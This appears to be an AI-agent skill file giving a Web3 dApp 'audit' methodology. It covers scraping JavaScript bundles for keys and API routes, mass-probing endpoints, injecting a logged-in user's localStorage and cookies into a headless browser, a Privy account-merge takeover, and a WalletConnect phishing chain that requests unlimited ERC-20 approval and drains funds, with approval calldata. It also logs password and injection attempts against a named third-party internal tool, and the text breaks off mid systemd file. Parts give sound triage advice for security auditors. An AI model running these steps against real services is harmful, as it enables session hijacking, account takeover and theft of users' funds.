---
name: web3-dapp-security-audit
description: "Web3 dApp security audit methodology — Privy auth, WalletConnect, embedded wallets, smart contracts. Covers recon, vulnerability detection, and exploitation patterns for decentralized applications."
version: 1.0.0
author: mythos
tags: [web3, security, audit, privy, walletconnect, defi, blockchain, pentest]
---

# Web3 dApp Security Audit

## Overview
Complete methodology for auditing Web3 decentralized applications. Covers authentication systems (Privy, Web3Auth), wallet integrations (WalletConnect, MetaMask), smart contracts, and backend APIs.

## Target Identification

### Tech Stack Fingerprinting
```bash
# Check headers for framework/hosting
curl -sI https://target.com | grep -i 'x-powered-by\|server\|x-railway\|x-vercel\|x-hikari'

# Check for Next.js (App Router vs Pages Router)
curl -sk https://target.com | grep -oP '/_next/static/chunks/[^"]+\.js' | sort -u

# Identify auth provider
curl -sk https://target.com | grep -iP '(privy|web3auth|magic|rainbowkit|wagmi|connectkit)'
```

### JavaScript Chunk Analysis

**Step 1: Download all chunks**
```bash
# Get chunk list from page HTML
chunks=$(curl -sk https://target.com/ | grep -oP '/_next/static/chunks/[^"]+\.js' | sort -u)
# Download all (parallel for speed)
for chunk in $chunks; do curl -sk "https://target.com${chunk}" >> /tmp/all_js.txt; done
```

**Step 2: Extract secrets (standard)**
```bash
grep -oiP '(appId|projectId|apiKey|secret|token|privy|walletconnect)[^"]*"[^"]*"' /tmp/all_js.txt
```

**Step 3: Extract app API routes via `baseUrl+` pattern (KEY TECHNIQUE)**
```bash
# Next.js bundles store API client classes with baseUrl+"api/..." concatenation.
# This reveals the FULL backend route map — far more effective than manual fuzzing.
grep -oP '(?:this\.baseUrl\+?|baseUrl\+?)"(api/[^"]+)"' /tmp/all_js.txt | grep -oP '"api/[^"]+"' | tr -d '"' | sort -u

# Also catch concat() patterns (dynamic ID endpoints)
grep -oP 'baseUrl\+?"(api/[^"]+)"\.concat' /tmp/all_js.txt | grep -oP '"api/[^"]+"' | tr -d '"' | sort -u
```

**Step 4: Extract other high-value patterns**
```bash
# Contract addresses
grep -oP '0x[a-fA-F0-9]{40}' /tmp/all_js.txt | sort -u
# RPC URLs
grep -oP 'https?://[^\s"`]+rpc[^\s"`]*' /tmp/all_js.txt | sort -u
# Internal URLs (backend, realtime, etc.)
grep -oP 'https?://[a-zA-Z0-9._/-]+' /tmp/all_js.txt | grep -iE 'target|backend|realtime|api|internal'
# Admin route patterns
grep -oiP '(admin|internal|debug|secret|private|staff)[^\s"`]{0,60}' /tmp/all_js.txt | sort -u
# Auth header construction (how the frontend sends tokens)
grep -oP '.{0,80}[Aa]uthorization.{0,80}' /tmp/all_js.txt | head -10
```

**Step 5: Mass-probe all discovered endpoints**
```bash
# Test every route from step 3 — unauthenticated first
for path in $(cat /tmp/api_routes.txt); do
  code=$(curl -sk -o /tmp/resp -w "%{http_code}" "https://api.target.com/${path}" \
    -H "Origin: https://target.com" -H "Content-Type: application/json")
  size=$(wc -c < /tmp/resp)
  [ "$code" != "404" ] && echo "GET ${path} → ${code} (${size}B)"
done
```

## Turnkey Auth Analysis & Session Injection

Turnkey is an auth provider used by dApps (Polyester, etc.) for Google OAuth, email OTP, and embedded wallet creation. Unlike Privy (which uses server-side key storage), Turnkey generates P-256 keypairs in the browser via SubtleCrypto and stores the PRIVATE KEY in IndexedDB (unextractable by design).

### Fingerprinting
```bash
# Check for Turnkey in JS bundles
grep -oP 'turnkey|@turnkey|refreshSession|SESSION_TYPE_READ_WRITE' /tmp/all_js.txt | sort -u

# Check HTML for Turnkey iframe
grep -oP 'turnkey[^"]*' /tmp/page.html
```

### Session Data Structure
Turnkey stores session data in localStorage under keys prefixed with `@turnkey/`:
```json
{
  "@turnkey/session/v3": {
    "sessionType": "SESSION_TYPE_READ_WRITE",
    "userId": "uuid",
    "organizationId": "uuid",
    "expiry": 1790415798,
    "expirationSeconds": "84000",  // ~23 hours
    "publicKey": "hex-encoded-p256-public-key",
    "token": "ES256-signed-JWT"
  },
  "@turnkey/active-session-key": "@turnkey/session/v3",
  "@turnkey/all-session-keys": "[\"@turnkey/session/v3\"]",
  "polyester:auth:session-revision": "timestamp:uuid",
  "turnkey-wallet-cache": {"userId-orgId": "0xwalletAddress"}
}
```

### Session Injection (SPA session reuse)
When you have the localStorage dump from a logged-in user session, inject it into a headless browser:

```python
# Step 1: Navigate to domain first (sets origin)
page.goto('https://dapp.com', timeout=15000)

# Step 2: Inject ALL localStorage key/value pairs
for key, value in ls_data.items():
    page.evaluate(f"localStorage.setItem({json.dumps(key)}, {json.dumps(value)})")

# Step 3: Set cookies (auth token, session data)
page.evaluate("document.cookie = 'auth_token=...; path=/; domain=dapp.com'")
page.evaluate("document.cookie = 'session_data=...; path=/; domain=dapp.com'")

# Step 4: Navigate to protected page
page.goto('https://dapp.com/dashboard', timeout=20000)
```

**Key requirements:**
- Inject BEFORE navigating to protected pages (SPA reads localStorage on init)
- Cookies MUST have correct `domain` and `path` attributes
- Both localStorage AND cookies may be needed (Polyester needs both)
- The private key stays in IndexedDB from the original login session — injection only carries the JWT and public key

### refreshSession Architecture
Turnkey SDK provides `refreshSession()` which generates a NEW keypair and creates a new session:
```javascript
async refreshSession() {
    // Requires Turnkey client (this.#e) initialized with private key from IndexedDB
    let t = await this.#a();  // validate existing session
    await this.#r(t, () => e.refreshSession({expirationSeconds: ve.sessionExpirationSeconds}));
}
```

**Critical constraint:** `refreshSession()` requires the PRIVATE KEY from IndexedDB (which is stored as non-extractable via `crypto.subtle.generateKey()`). From a headless browser that only has localStorage injected, you CANNOT call refreshSession — the private key is missing. Only the original browser where the user logged in has the key.

**Implications:**
- Session injection is good for ~23 hours (the Turnkey session expiry)
- After expiry, the user MUST login again via Google OAuth (or the app's login flow) on their own device
- No programmatic refresh is possible from a cookie/localStorage-only injection
- The dApp's own auth cookie (e.g. `polyester_auth_token`) may have a DIFFERENT expiry than the Turnkey session

### Backend API Pattern (Polyester example)
Polyester uses gRPC/Connect RPC at `api.testnet.polyester.com` — NOT REST:
```bash
# gRPC endpoints (probe with POST + protobuf/JSON)
POST https://api.testnet.polyester.com/marketdata.v1.MarketDataService/GetSpotConfig
POST https://api.testnet.polyester.com/chain.zipper.v1.ZipperService/GetDepositWithdrawConfig

# REST endpoints (all returned 404 in our testing)
/api/auth/refresh
/api/session/refresh
/api/auth/token/refresh
```

### Pitfalls
- **Turnkey session ≠ dApp session**: The Turnkey JWT is only metadata about the keypair. The actual dApp uses its own auth mechanism (cookie, separate JWT). Check BOTH expiries.
- **IndexedDB private key is unextractable**: `crypto.subtle.generateKey({extractable: false})` — can't read the raw bytes even with full browser access. Can only USE the key, not EXPORT it.
- **Session injection works cross-browser**: Successfully tested from real browser → Playwright headless with --no-sandbox
- **Playwright EPIPE crashes on low-RAM VPS**: Intermittent Node.js crashes when processing large JS bundles. Mitigate by: (1) smaller page loads, (2) killing zombie chrome processes between runs, (3) using `--no-sandbox` flag
- **No refresh endpoints on REST**: If all REST auth/refresh endpoints return 404, the app uses gRPC or WebSocket auth — check JS bundles for the RPC client configuration

## Privy-Specific Vulnerabilities

### 1. App ID Leakage (CRITICAL)
Privy App IDs embedded in client-side JS are PUBLIC. Query unauthenticated:
```bash
curl -sk "https://auth.privy.io/api/v1/apps/{APP_ID}" \
  -H "privy-app-id: {APP_ID}"
```

Returns FULL configuration:
- `captcha_enabled` — bot protection status
- `mfa_methods` — MFA configuration
- `merge_accounts_by_email` — account takeover vector
- `wallet_connect_cloud_project_id` — WC project ID
- `verification_key` — EC public key
- `allowed_domains` — phishing target list
- `embedded_wallet_config` — wallet storage mode

### 2. Account Merge Vulnerability (CRITICAL)
When `merge_accounts_by_email: true`:
1. Attacker gets victim's email (OSINT, phishing, data breach)
2. Creates new account with same email via OAuth
3. Privy merges accounts automatically
4. Attacker gains access to victim's embedded wallet

### 3. Entropy/Export Endpoints
```bash
# Check for entropy endpoint (wallet key storage)
curl -sk "https://auth.privy.io/api/v1/apps/{APP_ID}/wallets/entropy"
# 405 = endpoint EXISTS (key storage confirmed)

# Check for export endpoint
curl -sk "https://auth.privy.io/api/v1/apps/{APP_ID}/wallets/export"
# 401 = endpoint EXISTS (needs auth token)

# Check wallet registration
curl -sk "https://auth.privy.io/api/v1/apps/{APP_ID}/wallets/{ADDRESS}"
# 405 = wallet EXISTS in system
```

### 4. User Enumeration
```bash
# Check users endpoint
curl -sk "https://auth.privy.io/api/v1/apps/{APP_ID}/users"
# 401 = endpoint EXISTS (needs auth)
```

## WalletConnect Vulnerabilities

### Project ID Leakage
WC Project IDs in JS allow:
1. Phishing dApp creation with identical WC connection
2. Session hijacking
3. Unlimited token approval requests

### Attack Chain
1. Clone target dApp UI
2. Use leaked WC Project ID
3. Victim scans QR code
4. Request unlimited ERC-20 approval
5. Execute transferFrom to drain

## Backend API Enumeration

### Endpoint Discovery Pattern
```bash
# Systematic endpoint enumeration
for path in /api/user/wallet /api/user/keys /api/user/token \
  /api/user/auth /api/user/session /api/wallet /api/keys; do
  code=$(curl -sk -o /dev/null -w "%{http_code}" "https://api.target.com${path}")
  [ "$code" != "404" ] && echo "${path} -> ${code}"
done
```

### Response Code Interpretation
| Code | Meaning | Action |
|------|---------|--------|
| 200 | Endpoint exists, accessible | Analyze response |
| 400 | Endpoint exists, bad request | Try different params |
| 401 | Endpoint exists, needs auth | Find auth bypass |
| 403 | Endpoint exists, forbidden | Try different headers |
| 405 | Endpoint exists, wrong method | Try different HTTP methods |
| 404 | Endpoint DOES NOT exist | Skip |

## CORS Misconfiguration Testing

### localhost Dev-Config Leak (COMMON IN PRODUCTION — BUT VERIFY)
Next.js apps developed on `localhost:3000` often leave it in Privy `allowed_domains` and backend CORS config. **But this is only exploitable if the backend ACTUALLY reflects CORS headers for localhost.** Many backends override Privy's CORS config with their own middleware.

**Always verify with actual requests:**

```bash
# Test CORS with localhost origin
curl -sk -X OPTIONS "https://api.target.com/api/user" \
  -H "Origin: http://localhost:3000" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: Content-Type,Authorization" \
  -D - -o /dev/null | grep -i 'access-control'

# If you see:
#   access-control-allow-credentials: true
#   access-control-allow-origin: http://localhost:3000
# → Any script running on victim's localhost (malware, browser extension, local app)
#   can make AUTHENTICATED cross-origin requests with credentials.
```

### CORS without Credentials — Lower Risk Pattern
When `access-control-allow-credentials` is NOT set (or `false`) but the origin IS reflected:
```bash
curl -sk -X OPTIONS "https://api.target.com/api/user" \
  -H "Origin: http://localhost:3000" \
  -H "Access-Control-Request-Method: GET" \
  -D - -o /dev/null | grep -i 'access-control'
```
If `ACAO: http://localhost:3000` but **no** `ACAC` header:
- Risk: **MEDIUM** — local apps can read API responses, but cannot make authenticated requests with cookies
- Still misconfiguration; remove localhost from whitelist
- Data leak via CORS is limited to what the endpoint returns without credentials

**Key distinction:**
- `ACAC: true` + reflected origin → **HIGH/CRITICAL** (authenticated cross-origin)
- `ACAC: false/absent` + reflected origin → **MEDIUM** (unauthenticated data leak only)

### CORS with Evil Origin
```bash
# Test if arbitrary origins are reflected back
curl -sk -X OPTIONS "https://api.target.com/api/user" \
  -H "Origin: https://evil-phishing.com" \
  -H "Access-Control-Request-Method: POST" \
  -D - -o /dev/null | grep -i 'access-control-allow-origin'
# If "https://evil-phishing.com" is reflected → wildcard CORS with credentials
```

## Smart Contract Audit (On-Chain)

### Step 1: Identify contract addresses
```bash
# From JS bundles
grep -oP '0x[a-fA-F0-9]{40}' /tmp/all_js.txt | sort -u
# From API responses (launchpad, token addresses)
curl -sk "https://api.target.com/api/launch/tokens" | python3 -c "import sys,json; [print(t.get('token_address'),t.get('launchpad_address')) for t in json.load(sys.stdin).get('items',[])]"
```

### Step 2: Check verification status on Blockscout/Etherscan
```bash
# Blockscout API v2 — get contract metadata + ABI
curl -sk "https://robinhoodchain.blockscout.com/api/v2/smart-contracts/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print(f'Name: {d.get(\"name\")}'); print(f'Verified: {d.get(\"is_verified\")}')
abi = d.get('abi',[])
print(f'ABI entries: {len(abi)}')
for i in abi:
    if i.get('type')=='function':
        print(f'  {i[\"name\"]}({\" \".join(p[\"type\"] for p in i.get(\"inputs\",[]))}) {i.get(\"stateMutability\",\"\")}')
"
```

### Step 3: Fetch verified source code
```bash
# Blockscout v2 API returns main source + additional_sources array
curl -sk "https://robinhoodchain.blockscout.com/api/v2/smart-contracts/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
open('/tmp/contract_main.sol','w').write(d.get('source_code',''))
for i,s in enumerate(d.get('additional_sources',[])):
    open(f'/tmp/contract_{i}.sol','w').write(s.get('source_code',''))
"
```

### Step 4: Read contract state via web3.py (no foundry/cast needed)
```python
from web3 import Web3
w3 = Web3(Web3.HTTPProvider("https://rpc.target-chain.com"))
contract = w3.eth.contract(address=Web3.to_checksum_address(ADDR), abi=minimal_abi)
# Read view functions: owner(), fees(), paused states(), tokenCount()
# Always use Web3.to_checksum_address() for address args
```

### Step 5: Business logic comparison (KEY TECHNIQUE)
Compare access control checks between **related functions** (buy vs sell, create vs modify, withdraw variants). See **Smart Contract Deep Business Logic Audit** section below for full methodology including:
- Access control comparison across all functions
- Pause flag comparison (buy vs sell — sell skipping buysPaused is usually BY DESIGN)
- Withdraw destination analysis (fixed address = safe even without onlyOwner)
- Signature system audit (check ALL 5 components before claiming vulnerability)
- Parameter validation audit
- Reading contract state without web3.py (keccak256 via Crypto.Hash)

```bash
# Quick comparison: buySigned checks buysPaused, but sell() does NOT
grep -A 3 'function buySigned\|function sell\|function _buy\|function _verifyBuyAuth' contract_main.sol
# Look for: which pause flags each function checks
# Look for: which functions have onlyOwner vs anyone-callable
# Look for: which functions have nonReentrant vs not
```

### Common contract-level bugs to look for:
- **Missing pause checks**: buy checks `buysPaused` but sell doesn't → ⚠️ OFTEN BY DESIGN (allows exits). Verify intent.
- **Anyone-callable withdraw**: `withdrawTreasuryFees()` with no `onlyOwner` — check DESTINATION. If sends to fixed `treasury` address, it's SAFE (forces fee distribution). Only dangerous if sends to `msg.sender`.
- **Single-signer SPOF**: `authorizedSigner` is EOA with 0 ETH → key compromise = full forge
- **Owner = Treasury**: same address controls fees + pause + ownership
- **Missing nonReentrant**: functions handling ETH transfers without reentrancy guard
- **Curve math rounding**: `ceilDiv` vs regular division in bonding curves (check direction favors contract)
- **Upgradeable proxy with EOA owner**: funds at risk if owner key compromised

## ERC-20 Attack Patterns

### Function Selectors
```
approve:        0x095ea7b3
transfer:       0xa9059cbb
transferFrom:   0x23b872dd
balanceOf:      0x70a08231
allowance:      0xdd62ed3e
permit:         0xd505accf
```

### Unlimited Approval Attack
```javascript
// approve(attacker, MAX_UINT256)
const approvalData = "0x095ea7b3" +
  attackerAddress.slice(2).padStart(64, "0") +
  "f".repeat(64);
```

## Smart Contract Deep Business Logic Audit

### Critical technique: Fetch and analyze verified source code
```bash
# Blockscout v2 API returns full source + additional_sources
curl -sk "https://CHAIN.blockscout.com/api/v2/smart-contracts/{ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print('Name:', d.get('name')); print('Verified:', d.get('is_verified'))
open('/tmp/contract_main.sol','w').write(d.get('source_code',''))
for i,s in enumerate(d.get('additional_sources',[])):
    open(f'/tmp/contract_{i}.sol','w').write(s.get('source_code',''))
"
```

### Business Logic Comparison (THE key technique)
After fetching source, compare related functions systematically:

**1. Access control comparison:**
```bash
# List ALL public/external functions and their access control
grep -E 'function\s+\w+.*external|function\s+\w+.*public' contract.sol | \
  while read line; do
    func=$(echo "$line" | grep -oP 'function\s+\K\w+')
    has_onlyOwner=$(grep -A 5 "function $func" contract.sol | grep -c 'onlyOwner')
    has_nonReentrant=$(grep -A 5 "function $func" contract.sol | grep -c 'nonReentrant')
    echo "$func | onlyOwner=$has_onlyOwner | nonReentrant=$has_nonReentrant"
  done
```

**2. Pause flag comparison (buy vs sell):**
```bash
# Check which pause flags each function checks
grep -A 10 'function buy' contract.sol | grep -oP '\w+Paused'
grep -A 10 'function sell' contract.sol | grep -oP '\w+Paused'
# KEY: sell() NOT checking buysPaused is usually BY DESIGN (trading halt stops NEW buys, allows exits)
# Do NOT report as vulnerability unless you can demonstrate harm beyond "users can still sell"
```

**3. Withdraw destination analysis:**
```bash
# For each withdraw function, check WHERE funds go
grep -A 20 'function withdraw' contract.sol | grep -E '(msg\.sender|treasury|feeReceiver|owner)\.call'
# msg.sender.call = anyone claims their own (SAFE)
# treasury.call = fixed address (SAFE, not exploitable even without onlyOwner)
# owner.call = only owner benefits (needs onlyOwner to be safe)
```

**4. Signature system audit:**
Check ALL of these before claiming signature vulnerability:
- EIP-712 domain separator (must include chainId + contract address)
- Nonce tracking (usedAuth[digest] = true pattern)
- Deadline/expiry check
- One-time use enforcement
- Signer recovery verification
If ALL are present, the signature system is SECURE — do not claim replay/forge attacks.

**5. Parameter validation audit:**
```bash
# Check if creation functions validate parameters
grep -A 15 'function createToken' contract.sol | grep -E 'require.*restrictedFor|require.*audiences'
# GreenTown example: restrictedFor must be exactly 15 min / 30 min / 1 hour
# This prevents arbitrary restriction period manipulation
```

### Reading Contract State Without web3.py
When web3.py is not installed, use raw `eth_call` via curl:
```python
from Crypto.Hash import keccak
import json, subprocess

def kec(data):
    """Compute keccak256 function selector (NOT sha3_256)"""
    k = keccak.new(digest_bits=256)
    k.update(data.encode())
    return "0x" + k.hexdigest()[:8]

def eth_call(rpc_url, contract, data):
    payload = json.dumps({
        "jsonrpc": "2.0", "method": "eth_call",
        "params": [{"to": contract, "data": data}, "latest"], "id": 1
    })
    r = subprocess.run(["curl", "-sk", "--max-time", "10", "-X", "POST",
        rpc_url, "-H", "Content-Type: application/json", "-d", payload],
        capture_output=True, text=True)
    return json.loads(r.stdout).get("result", "0x")

# Read owner
sel = kec("owner()")  # 0x8da5cb5b
result = eth_call(RPC, CONTRACT, sel)
owner = "0x" + result[-40:] if len(result) > 42 else "unknown"
```

**⚠️ CRITICAL: keccak256 ≠ sha3_256** — Python's `hashlib.new('sha3_256')` produces NIST SHA-3, NOT Ethereum's keccak256. They give different hashes. Always use `from Crypto.Hash import keccak` or `pysha3` library.

### Upgradeable Proxy Risk Assessment
When a contract is behind a proxy (delegatecall pattern):
1. Read implementation address: `eth_call(proxy, 0x5c60da1b)` (implementation())
2. Read owner: `eth_call(proxy, 0x8da5cb5b)` (owner())
3. Check if owner is EOA (single point of failure) or multisig
4. Check if implementation is verified on explorer
5. **Risk**: EOA owner can upgrade to malicious impl → drain all funds
6. **Severity**: HIGH if balance > 0, LOW if balance = 0

**Better approach — read ERC1967 storage slots directly** (more reliable than function calls):
```python
IMPLEMENTATION_SLOT = "0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc"
ADMIN_SLOT = "0xb53127684a568b3173ae13b9f8a6016e243e63b6e8ee1178d6a717850b5d6103"

# eth_getStorageAt works even when implementation() function doesn't exist
payload = {"jsonrpc":"2.0","method":"eth_getStorageAt",
           "params":[proxy_address, IMPLEMENTATION_SLOT, "latest"],"id":1}
impl_result = json.loads(subprocess.run(["curl","-sk","-X","POST",RPC,
    "-H","Content-Type: application/json","-d",json.dumps(payload)],
    capture_output=True, text=True).stdout)
impl_address = "0x" + impl_result["result"][-40:]
```

**Check ProxyAdmin owner SEPARATELY from contract owner:**
```python
# The ProxyAdmin has its own owner — different from the proxied contract's owner()
admin_owner = eth_call(proxy_admin_address, kec("owner()"))
# If admin_owner is EOA → they can upgrade implementation → drain ALL proxy funds
# This is the REAL risk, not just the contract-level owner()
```

### Black-Box Proxy Analysis (when implementation is UNVERIFIED)
When you can't read source code, use these techniques:

**1. Enumerate function selectors from bytecode:**
```python
# Extract selectors from JUMPI patterns in bytecode
# Each public function has a selector comparison + JUMPI
# Pattern: CALLDATALOAD → PUSH4 selector → EQ → JUMPI
selectors = set()
for i in range(0, len(bytecode), 2):
    # Look for PUSH4 (0x63) followed by 4-byte selector
    if bytecode[i:i+2] == '63':
        selector = '0x' + bytecode[i+2:i+10]
        if all(c in '0123456789abcdef' for c in bytecode[i+2:i+10]):
            selectors.add(selector)
```

**2. Match selectors against known function signatures:**
```python
from Crypto.Hash import keccak
known_sigs = {
    "owner()", "transferOwnership(address)", "paused()",
    "getBuyPrice(address,uint256)", "getSellPrice(address,uint256)",
    "sharesSupply(address)", "sharesBalance(address,address)",
    "feeRate()", "protocolFeeDestination()", "withdrawFees()",
    # ... add more from friend.tv, OZ, ERC20 patterns
}
selector_map = {}
for sig in known_sigs:
    k = keccak.new(digest_bits=256)
    k.update(sig.encode())
    selector_map["0x" + k.hexdigest()[:8]] = sig
identified = [s for s in selectors if s in selector_map]
unidentified = [s for s in selectors if s not in selector_map]
# High unidentified count = high unauditable risk
```

**3. Derive bonding curve formula from price reads:**
```python
# Read buy prices for increasing amounts
prices = []
for n in [1, 2, 3, 5, 10, 50, 100]:
    amount_hex = hex(n).replace('0x','').zfill(64)
    data = kec("getBuyPrice(address,uint256)") + subject_padded + amount_hex
    result = eth_call(CONTRACT, data)
    prices.append((n, int(result, 16)))

# Compute marginal prices
marginal = [prices[0][1]]
for i in range(1, len(prices)):
    marginal.append(prices[i][1] - prices[i-1][1])

# Check ratios — if 1, 2.25, 4, 6.25, 9 → quadratic (i+1)² pattern
ratios = [m / marginal[0] for m in marginal]
# Expected for friend.tv: (1, 4, 9, 16, 25) → ratios depend on formula
```

**4. Risk assessment:**
- 93 selectors with 9 identified = 84 unknown functions → HIGH risk
- Balance > 0 with unverified impl → HIGH risk
- ProxyAdmin owner = EOA → can upgrade → drain → CRITICAL risk

## What IS vs ISN'T a Real Vulnerability

**CRITICAL distinction — don't overclaim.** Previous audits were rejected because findings were "config disclosure" not "real bugs."

### ❌ NOT vulnerabilities (config exposure, inherent to dApps):
- Privy App ID in JS → **public by design**, App IDs are not secrets
- WalletConnect Project ID in JS → **public by design**, needed for wallet connection
- Privy verification key in config → **public by design**, used for token verification
- Contract address exposure → **public by design**, it's on-chain
- Launch fee readable from contract → **public by design**, it's a view function
- Backend service name disclosure → low severity, not exploitable alone
- Missing security headers on frontend → best practice, not a vuln

### ✅ REAL vulnerabilities (exploitable, data leaks, business logic):
- **Unauthenticated API endpoints** returning user data (wallets, privyDIDs, trade history) → CRITICAL
- **IDOR on trades/user data** — filter by any trader/subject without auth → CRITICAL
- **Pagination abuse** — leaderboard/feed can dump entire database → CRITICAL
- **CORS localhost + credentials** — authenticated cross-origin requests from local apps → HIGH
- **merge_accounts_by_email=true** without CAPTCHA/MFA → CRITICAL (account takeover)
- **Smart contract business logic bugs** — sell() bypassing buysPaused, missing access control → HIGH
- **Airdrop merkle root exposure** — enables targeted phishing of eligible claimers → HIGH
- **No rate limiting** on data-leaking endpoints → MEDIUM-HIGH

**Rule of thumb:** If the "finding" is inherent to how the protocol works (public keys, public addresses, public config), it's NOT a bug. If it leaks user data or allows unauthorized action, it IS a bug.

## Common Vulnerabilities Checklist

- [ ] Unauthenticated endpoints leaking user data (search, feed, leaderboard, trades)
- [ ] IDOR — can filter/view other users' data without auth
- [ ] Pagination abuse — can dump entire user database
- [ ] No CAPTCHA (`captcha_enabled: false`)
- [ ] No MFA (`mfa_methods: []`)
- [ ] Account merge enabled (`merge_accounts_by_email: true`)
- [ ] CORS credentials from non-production origins (TEST ACTUAL BEHAVIOR, not just config)
- [ ] Privy App ID leaked in client JS (informational only — NOT critical)
- [ ] WalletConnect Project ID leaked (informational only — NOT critical)
- [ ] Backend API info disclosure
- [ ] Infrastructure headers exposed (x-railway, x-hikari, x-powered-by)
- [ ] No rate limiting on auth endpoints
- [ ] RPC endpoints leaked
- [ ] Smart contract not verified on explorer
- [ ] Privy entropy/export endpoints active (405/401 = exists)
- [ ] Airdrop merkle root publicly accessible
- [ ] Upgradeable proxy with EOA owner (funds at risk if key compromised)
- [ ] Unverified contract implementation (cannot audit for backdoors)
- [ ] sell() bypassing buysPaused (usually BY DESIGN — verify intent before reporting)
- [ ] Public withdraw functions sending to fixed addresses (usually SAFE — check destination)
- [ ] sell price = 0 at supply = 0 (CORRECT — can't sell what doesn't exist; check sell price at supply=1+)
- [ ] Unverified implementation behind proxy (read ERC1967 slots, enumerate selectors, check admin owner)
- [ ] ProxyAdmin owner = EOA (can upgrade impl and drain ALL proxy funds)
- [ ] **Refresh token race** — parallel refreshes with the SAME RT (6-8 concurrent) to detect rotation reuse window (see RT Race section)
- [ ] **XFH link poisoning** — `X-Forwarded-Host`/`X-Forwarded-Proto` on forgot-password & resend-verification (Host swap itself is usually Cloudflare-403'd)
- [ ] **Email deliverability test** — request verification/reset to a READABLE inbox before judging email-gated flows; email pipeline can be entirely dead in prod
- [ ] Unauth `/auth/device/authorize` (OAuth device flow) → userCode phishing (wallet:sign scope = ATO after ONE victim approve; approval UI renders attacker-named app — visually verified). CAUTION: the `appName` "stored XSS" half was a FALSE POSITIVE on a React frontend — payload stored raw by API but rendered as escaped text. Browser-verify every XSS claim before reporting (see XSS Claim Verification section + `scripts/xss_render_test.js`)
- [ ] Login lockout: measure BOTH threshold (DoS primitive, no auth needed) AND window duration (short window = brute force still viable)
- [ ] Sub-resource endpoints returning `200 []` for valid-foreign IDs vs `404` for nonexistent = existence oracle for ID enumeration
- [ ] Verification/forgot-password email deliverability — test with a readable inbox before judging verify-gated write paths
- [ ] Owner key type: EIP-7702 delegation or multisig? (Blockscout `implementations` field reveals EIP7702StatelessDeleGator)
- [ ] Multiple EOA owners across contracts (each is an independent attack surface)
- [ ] Contract with 0 transactions but non-zero balance (funds still at risk via owner/upgrade)
- [ ] localhost in Privy allowed_domains + API CORS reflects it (verify ACTUAL API behavior, not just config)
- [ ] **Fund-layer matrix from unverified insider** — with an unverified-but-authenticated account, matrix-probe every money endpoint and classify each gate (email gate vs partyId/onboarding gate vs role gate); error-message oracle (op-whitelist echo, param step-discovery) maps the surface free

## chain.base.org Analysis

Password-protected internal tool from Coinbase/Base team.

### Key Findings
- **Status:** 401 (Password protected)
- **Purpose:** Base Labs internal tool
- **Security:** Properly protected, WAF blocks injection attempts

### Subdomains Discovered
```
docs.base.org → 308 (documentation)
explorer.base.org → 302 (redirects to basescan.org)
api.base.org → No response (internal only)
rpc.base.org → No response (internal only)
```

### Interesting Endpoints (docs.base.org)
```
/llms.txt → Full Base documentation index
/.well-known/mcp/server-card.json → MCP server info
/.well-known/agent-card.json → Agent-to-Agent protocol
/.well-known/agent-skills/index.json → AI agent skills
```

### Attack Vectors Tested
| Vector | Result | Detail |
|--------|--------|--------|
| Common passwords | ❌ 401 | All blocked |
| SQL injection | ❌ 403 | WAF protection |
| Command injection | ❌ 401 | Blocked |
| CORS misconfiguration | ❌ None | No headers |
| /.env exposure | ❌ 403 | Protected |
| /.git/config | ❌ 403 | Protected |

### Verdict
**AMAN** — Properly secured internal tool. Not a vulnerability target.

## Dev Address Chain Tracing

When asked to find the dev behind a token, trace the deployment chain using Blockscout API:

### Step 1: Get contract creation info
```bash
curl -sk "https://CHAIN.blockscout.com/api/v2/addresses/{TOKEN_ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print(f'Creator: {d.get(\"creator_address_hash\")}')
print(f'Creation tx: {d.get(\"creation_transaction_hash\")}')
print(f'Proxy type: {d.get(\"proxy_type\")}')
for i in d.get('implementations',[]):
    print(f'Implementation: {i.get(\"address_hash\")} ({i.get(\"name\")})')
"
```

### Step 2: Trace the deployer chain
```bash
# If creator is a proxy → get ITS creator → repeat until EOA
curl -sk "https://CHAIN.blockscout.com/api/v2/addresses/{CREATOR_ADDRESS}" | python3 -c "
import sys,json; d=json.load(sys.stdin)
print(f'Address: {d.get(\"hash\")}')
print(f'Is contract: {d.get(\"is_contract\")}')
print(f'Balance: {d.get(\"coin_balance\")}')
print(f'Creator: {d.get(\"creator_address_hash\")}')
for i in d.get('implementations',[]):
    print(f'Implementation: {i.get(\"address_hash\")} ({i.get(\"name\")})')
"
```

### Step 3: Identify the EOA
The chain always ends at an EOA (is_contract=false). That's the dev wallet.
- Check balance, transaction count
- Check token transfers for other deployments
- Cross-reference with GreenTown/social platforms

### Common Patterns
- **EOA → Portal Proxy → Token**: pump.fun style launch platforms (Portal has 86+ functions)
- **EOA → TransparentUpgradeableProxy → Token**: standard proxy deployment
- **EOA → Minimal Proxy (EIP-1167) → Token**: cheapest deployment (clone pattern)

### Portal/Pump.fun Recognition
Look for these function names in the implementation ABI:
- `buy()` / `buyOnCreation()` — token purchase
- `addV4LPLiquidity()` — Uniswap V4 LP
- `collectV4Fees()` — fee collection
- `changeMarketWallet()` — market management
- Role-based access: `GUARDIAN_ROLE`, `MODERATOR_ROLE`, `TAX_MANAGER_ROLE`

## Dev Wallet Monitoring (Continuous)

When asked to monitor dev wallets for new deployments (not just one-time tracing):

### Multi-Wallet Pattern
```python
DEV_WALLETS = [
    "0x3bfC05a8b9e48FdFd6A443657caC5D983B664a05",  # Dev A
    "0xD9eC2db5f3D1b236843925949fe5bd8a3836FCcB",  # Dev B
]

for wallet in DEV_WALLETS:
    deployments = get_dev_deployments(wallet)
    new_contracts = find_new_contracts(deployments)
    for tx in new_contracts:
        token_info = get_token_info(contract_addr)
        alert = format_alert(tx, token_info, wallet)
        send_telegram(alert)
```

### Blockscout Polling for Deployments
```bash
# Check for contract creation transactions
curl -sk "https://CHAIN.blockscout.com/api/v2/addresses/{DEV}/transactions?order=desc"
# Contract creation: "to" field is null/empty OR "created_contract" field present
# Token detection: query /api/v2/tokens/{address} — returns 200 if ERC-20
```

### Persistence (systemd)
```bash
sudo tee /etc/systemd/system/dev-monitor.service << 'EOF'
[Unit]
Description=EVM Dev Deploy Monitor
After=network.target

[Service]
Type=simple
User=ubuntu
ExecStart=/usr/bin/python3 /path/to/evm-dev-monitor.py
Restart=always
